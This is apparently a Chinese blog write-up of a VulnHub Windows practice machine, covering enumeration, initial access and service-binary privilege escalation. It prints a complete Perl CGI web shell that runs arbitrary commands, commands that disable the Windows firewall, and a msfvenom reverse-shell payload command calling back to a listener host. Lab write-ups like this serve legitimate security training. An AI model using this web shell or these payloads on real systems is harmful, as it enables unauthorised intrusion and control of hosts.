---
title: "VulnHub · dev randomscream"
published: 2024-10-11T13:00:00.000+00:00
description: "头一次打vulnhub的windows靶机，不太好配置啊： 先看FTP： 文件挺多的，但是都没读取权限： 80端口也没扫出东西，这个root可能是80端口，然后看一下UPD的TFTP： 随便尝试了一下： 但是php反弹shell失败了，可能"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
头一次打vulnhub的windows靶机，不太好配置啊：

## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

## 渗透

先看FTP：

![](./img-03.webp)

文件挺多的，但是都没读取权限：

![](./img-04.webp)

80端口也没扫出东西，这个root可能是80端口，然后看一下UPD的TFTP：

随便尝试了一下：

![](./img-05.webp)

但是php反弹shell失败了，可能没有PHP的环境：

![](./img-06.webp)

这里查了一些资料，cgi程序：

![](./img-07.webp)

![](./img-08.webp)

这些语言都可以实现，然后，poc如下：

```
use CGI;
use Cwd;
print CGI::header( -type => 'text/html' );
my $command = CGI::param('command');
my $pwd = CGI::param('pwd') || '';
my $password = CGI::param('password');
my $filename = CGI->script_name() ;

if ( $password ne 'yourpassword' ) {
    print "Please provide a valid password.\n";
    exit(0)
}

$pwd = $pwd eq '' ? `pwd` : $pwd;
my $home = Cwd::cwd();
chdir($pwd);

my $result='';

if ($command =~ /^cd\s*(.*)/) {
  my $dir = $1 or '';
  if ($dir eq '') {
    chdir($home);
  } else {
    chdir($dir);
  }
  $pwd = Cwd::cwd(); 
  $result = `ls -la`;
} else {
  $result = `$command`;
}

print <<EOF;
<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html><head>
<meta content="text/html; charset=ISO-8859-1" http-equiv="content-type"><title>console</title>
<script>
window.onload = function(){
        document.getElementById("command").focus();
        }

</script>
<style type="text/css">
.wide1 {
border-width: thick;
width: 100%;
height: 600px;
}
.wide2 {
setFocus;
border-width: thick;
width: 100%;
}
</style>
</head><body>
<p>
Script: $filename PWD: $pwd <br/>
<textarea class="wide1" readonly="readonly" cols="1" rows="1" name="result">
$result
</textarea></p>
<form method="get" action="$filename" name="command">Command:&nbsp;
<input class="wide2" name="command" id="command"><br>
<input name="password" value="$password" type="hidden">
<input name="pwd" value="$pwd" type="hidden">
</form>
<br>
</body></html>
EOF

exit 0;
```

使用方式：

![](./img-09.webp)

查看防火墙状态：

```
netsh firewall show state
```

关闭防火墙：

```
net stop sharedaccess
sc config sharedaccess status= disable
```

![](./img-10.webp)

![](./img-11.webp)

上传nc.exe，反弹shell：

![](./img-12.webp)

![](./img-13.webp)

## 提权

windows单机提权确实比较少：

tasklist /V查看进程信息：

![](./img-14.webp)

net start查看服务列表：

![](./img-15.webp)

dir /s | findstr "FileZilla server.exe"

查询FileZilla server.exe文件：

![](./img-16.webp)

生成木马，上传：

这种格式的木马可以直接用NC监听：

```
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.5.66 LPORT=8889 -f exe > reverse_sys_tcpshell.exe
```

![](./img-17.webp)

记得改成binary

![](./img-18.webp)

停止服务：

net stop "FileZilla Server FTP server"

![](./img-19.webp)

覆盖服务：

![](./img-20.webp)

开启监听，然后启动服务：

net start "FileZilla Server FTP server"

![](./img-21.webp)

![](./img-22.webp)

运行不了whoami，只能通过这种进程的方式来证明权限：

![](./img-23.webp)